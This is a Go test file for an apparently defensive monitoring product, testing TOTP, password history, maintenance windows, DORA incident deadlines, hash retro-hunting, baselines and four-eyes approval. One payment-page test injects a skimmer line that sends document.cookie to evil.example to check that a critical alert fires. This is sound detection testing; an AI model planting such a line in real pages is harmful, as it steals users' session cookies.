// Copyright (c) Optimium Nexus LLC. All rights reserved.

package saf

import (
	"bytes"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"
)

func TestTOTP(t *testing.T) {
	sec := newTOTPSecret()
	now := time.Now()
	code, _ := totpAt(sec, now.Unix()/30)
	step, ok := verifyTOTP(sec, code, 0, now)
	if !ok {
		t.Fatal("valid code rejected")
	}
	if _, ok := verifyTOTP(sec, code, step, now); ok {
		t.Fatal("replay accepted")
	}
	// RFC 6238 test vector (SHA1, T=59s): 94287082 -> last 6 digits 287082
	rfc := b32.EncodeToString([]byte("12345678901234567890"))
	if c, _ := totpAt(rfc, 59/30); c != "287082" {
		t.Fatalf("RFC vector: %s", c)
	}
}

func TestSealUnseal(t *testing.T) {
	a := newTestApp(t)
	s := a.seal("JBSWY3DPEHPK3PXP")
	if p, err := a.unseal(s); err != nil || p != "JBSWY3DPEHPK3PXP" {
		t.Fatal("seal roundtrip")
	}
}

func TestPasswordHistory(t *testing.T) {
	a := newTestApp(t)
	u := &User{ID: "u", Username: "x"}
	pws := []string{"Premier-Mot-2026!", "Deuxieme-Mot-2026!", "Troisieme-Mot-2026!", "Quatrieme-Mot-2026!"}
	for _, p := range pws {
		if err := a.setPassword(u, p, false); err != nil {
			t.Fatal(err)
		}
	}
	for _, p := range pws {
		if a.setPassword(u, p, false) == nil {
			t.Fatalf("reuse of %s accepted", p)
		}
	}
	if err := a.setPassword(u, "Cinquieme-Mot-2026!", false); err != nil {
		t.Fatal(err)
	}
	if err := a.setPassword(u, pws[0], false); err != nil {
		t.Fatalf("5th previous password should be allowed again: %v", err)
	}
}

func TestRecurringWindow(t *testing.T) {
	a := newTestApp(t)
	a.loc = time.UTC
	// Patch Tuesday: 2nd Tuesday of the month, 20:00-23:00.
	c := &Change{State: "approved", Recurrence: "monthly_nth", RecurDays: []int{2}, RecurNth: 2,
		Start: time.Date(2026, 1, 13, 20, 0, 0, 0, time.UTC), End: time.Date(2026, 1, 13, 23, 0, 0, 0, time.UTC)}
	if !a.changeActiveAt(c, time.Date(2026, 12, 8, 21, 30, 0, 0, time.UTC)) { // 8 Dec 2026 = 2nd Tuesday
		t.Fatal("Patch Tuesday window not active")
	}
	if a.changeActiveAt(c, time.Date(2026, 12, 1, 21, 30, 0, 0, time.UTC)) {
		t.Fatal("1st Tuesday must not match")
	}
	if a.changeActiveAt(c, time.Date(2026, 12, 8, 23, 30, 0, 0, time.UTC)) {
		t.Fatal("outside hours must not match")
	}
	w := &Change{State: "approved", Recurrence: "weekly", RecurDays: []int{6}, Start: time.Date(2026, 1, 3, 23, 0, 0, 0, time.UTC), End: time.Date(2026, 1, 4, 2, 0, 0, 0, time.UTC)}
	if !a.changeActiveAt(w, time.Date(2026, 12, 13, 1, 0, 0, 0, time.UTC)) { // Sunday 01:00, window opened Saturday 23:00
		t.Fatal("overnight weekly window")
	}
}

func TestDORA(t *testing.T) {
	if !doraSuggestMajor([]string{"critical_services", "malicious_access"}) || doraSuggestMajor([]string{"clients", "reputation", "economic"}) {
		t.Fatal("major suggestion")
	}
	det := time.Date(2026, 12, 1, 8, 0, 0, 0, time.UTC)
	inc := &Incident{DetectedAt: det, ClassifiedAt: det.Add(22 * time.Hour)}
	inc.recompute()
	if !inc.InitialDue.Equal(det.Add(24 * time.Hour)) {
		t.Fatalf("initial due must be capped at detection+24h: %v", inc.InitialDue)
	}
	inc.InitialSentAt = det.Add(23 * time.Hour)
	inc.recompute()
	if !inc.IntermediateDue.Equal(inc.InitialSentAt.Add(72 * time.Hour)) {
		t.Fatal("intermediate due")
	}
}

func testHost(a *App) *Host {
	h := &Host{ID: "h1", Hostname: "srv-core-01", Platform: "linux", Group: "production", Criticality: 3, NodeKeyHash: "x", HostIdentifier: "id"}
	a.Store.mu.Lock()
	a.Store.Hosts[h.ID] = h
	a.Store.mu.Unlock()
	return h
}

func TestReputationAndRetroHunt(t *testing.T) {
	a := newTestApp(t)
	h := testHost(a)
	bad := strings.Repeat("ab", 32)
	a.processEvents(h, []*Event{{Source: "osquery", Path: "/usr/local/bin/helper", Action: "created", SHA256: bad, TS: time.Now().UTC()}})
	a.FlushDeferred(true)
	before := len(a.Store.Alerts)
	n := a.retroHuntWith(map[string]string{bad: "skimmer"})
	if n != 1 || len(a.Store.Alerts) <= before-0 && a.Store.Alerts == nil {
		t.Fatalf("retro-hunt hits: %d", n)
	}
	var found bool
	for _, e := range a.Store.Events(nil, 10) {
		if e.Reputation == "malicious" && e.Severity == "critical" && e.AlertID != "" {
			found = true
		}
	}
	if !found {
		t.Fatal("malicious hash must yield a critical alert")
	}
}

// retroHuntWith registers then hunts (test helper).
func (a *App) retroHuntWith(m map[string]string) int {
	a.Store.mu.Lock()
	for k, v := range m {
		a.Store.Hashes[k] = &HashEntry{SHA256: k, Verdict: "malicious", Label: v, Source: "test"}
	}
	a.Store.mu.Unlock()
	return a.retroHunt(m)
}

func TestPromotionChain(t *testing.T) {
	a := newTestApp(t)
	h := testHost(a)
	b, _ := a.CreateBaseline(h.ID, "prf_linux_core", "", "t")
	a.Store.mu.Lock()
	for _, qid := range append([]string(nil), b.Parts...) {
		q := a.Store.Queries[qid]
		q.Status = "done"
		if strings.Contains(q.SQL, "'/etc/hosts'") {
			q.Rows = append(q.Rows, []byte(`{"path":"/etc/hosts","sha256":"aa","size":"10","mode":"0644","uid":"0","gid":"0","mtime":"1"}`))
		}
		a.onBaselineRows(q)
	}
	nb, err := a.promote(b, []Promotion{{Path: "/etc/hosts", Item: &BaselineItem{Path: "/etc/hosts", SHA256: "bb"}, Justification: "CHG1", By: "t"}}, "t")
	a.Store.mu.Unlock()
	if err != nil || nb.Version != 2 || nb.ParentSHA256 != b.ManifestSHA256 || !b.Superseded || nb.Items[0].SHA256 != "bb" || nb.Items[0].Mode != "0644" {
		t.Fatalf("promotion: %v %+v", err, nb)
	}
	if ok, msg := a.VerifyBaseline(nb); !ok {
		t.Fatal(msg)
	}
}

func TestHealthAlert(t *testing.T) {
	a := newTestApp(t)
	h := testHost(a)
	a.started = time.Now().Add(-time.Hour)
	h.LastSeen = time.Now().Add(-time.Hour)
	a.checkHealth()
	if h.HealthAlertID == "" || a.Store.Alerts[h.HealthAlertID].Kind != "health" {
		t.Fatal("silent agent must raise a 10.7.2 alert")
	}
	id := h.HealthAlertID
	h.LastSeen = time.Now()
	a.checkHealth()
	if h.HealthAlertID != "" || a.Store.Alerts[id].Status != "resolved" {
		t.Fatal("recovery must close the alert")
	}
}

func TestLogTruncation(t *testing.T) {
	row := func(size string) map[string]any {
		return map[string]any{"path": "/var/log/audit/audit.log", "size": size, "inode": "42", "mode": "0600", "uid": "0", "gid": "0"}
	}
	if normLogSnapshot("hx", row("1000")) != nil || normLogSnapshot("hx", row("2000")) != nil {
		t.Fatal("append must stay silent")
	}
	if e := normLogSnapshot("hx", row("10")); e == nil || e.Action != "truncated" {
		t.Fatal("truncation not detected")
	}
}

var jsMu sync.Mutex

func TestFourEyesAndPages(t *testing.T) {
	a := newTestApp(t)
	h := a.Handler()
	// payment page fixture
	js := "console.log('ok')"
	site := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/app.js" {
			jsMu.Lock()
			w.Write([]byte(js))
			jsMu.Unlock()
			return
		}
		w.Header().Set("Content-Security-Policy", "script-src 'self'")
		fmt.Fprint(w, `<html><script src="/app.js"></script><script>var t="abcdefghijklmnopqrstuvwxyz0123456789";</script></html>`)
	}))
	defer site.Close()
	a.Store.mu.Lock()
	var admin *User
	for _, u := range a.Store.Users {
		admin = u
	}
	admin.MFAEnabled = true
	st := a.Store.SettingsKV["global"]
	a.Store.mu.Unlock()
	tok := a.sessions.Create(admin.ID, "127.0.0.1")
	call := func(method, path string, body any) *httptest.ResponseRecorder {
		b, _ := json.Marshal(body)
		r := httptest.NewRequest(method, path, bytes.NewReader(b))
		r.Header.Set("X-SAF-Request", "1")
		r.AddCookie(&http.Cookie{Name: sessionCookie, Value: tok})
		w := httptest.NewRecorder()
		h.ServeHTTP(w, r)
		return w
	}
	if w := call("POST", "/api/pages", map[string]any{"name": "Paiement", "url": site.URL + "/pay", "enabled": true}); w.Code != 200 {
		t.Fatalf("page create: %d %s", w.Code, w.Body)
	}
	time.Sleep(300 * time.Millisecond) // initial background scan
	var pid string
	a.Store.mu.RLock()
	for id := range a.Store.Pages {
		pid = id
	}
	a.Store.mu.RUnlock()
	if err := a.scanPage(pid, "t"); err != nil {
		t.Fatal(err)
	}
	a.Store.mu.RLock()
	p := a.Store.Pages[pid]
	ok := len(p.Scripts) == 2 && p.Headers["Content-Security-Policy"] != ""
	a.Store.mu.RUnlock()
	if !ok {
		t.Fatalf("inventory: %+v", p.Scripts)
	}
	jsMu.Lock()
	js = "fetch('https://evil.example/c?'+document.cookie)"
	jsMu.Unlock()
	a.scanPage(pid, "t")
	var alerted bool
	a.Store.mu.RLock()
	for _, al := range a.Store.Alerts {
		if strings.Contains(al.Path, "#script:") && al.Severity == "critical" {
			alerted = true
		}
	}
	a.Store.mu.RUnlock()
	if !alerted {
		t.Fatal("modified payment script must raise a critical alert")
	}
	// four-eyes: with a single admin it cannot apply (bootstrap)...
	if !st.FourEyes || a.fourEyesEffective() {
		t.Fatal("four-eyes must be configured but not effective with one admin")
	}
	second := &User{ID: "u2", Username: "admin2", Role: "admin", MFAEnabled: true}
	a.Store.mu.Lock()
	a.Store.Users[second.ID] = second
	a.recountAdmins()
	a.Store.mu.Unlock()
	ns := *st
	ns.RequireMFA = false
	if w := call("PUT", "/api/settings", ns); w.Code != 202 {
		t.Fatalf("expected approval request, got %d %s", w.Code, w.Body)
	}
	if !a.Settings().RequireMFA {
		t.Fatal("setting changed without approval")
	}
	var apID string
	a.Store.mu.RLock()
	for id := range a.Store.Approvals {
		apID = id
	}
	a.Store.mu.RUnlock()
	if w := call("POST", "/api/approvals/"+apID+"/decide", map[string]string{"decision": "approve"}); w.Code != 403 {
		t.Fatalf("self-approval must be refused: %d", w.Code)
	}
	tok = a.sessions.Create(second.ID, "127.0.0.1")
	if w := call("POST", "/api/approvals/"+apID+"/decide", map[string]string{"decision": "approve"}); w.Code != 200 {
		t.Fatalf("approve: %d %s", w.Code, w.Body)
	}
	a.Store.mu.RLock()
	status := a.Store.Approvals[apID].Status
	a.Store.mu.RUnlock()
	if a.Settings().RequireMFA || status != "approved" {
		t.Fatalf("approved request not executed: %s", status)
	}
}
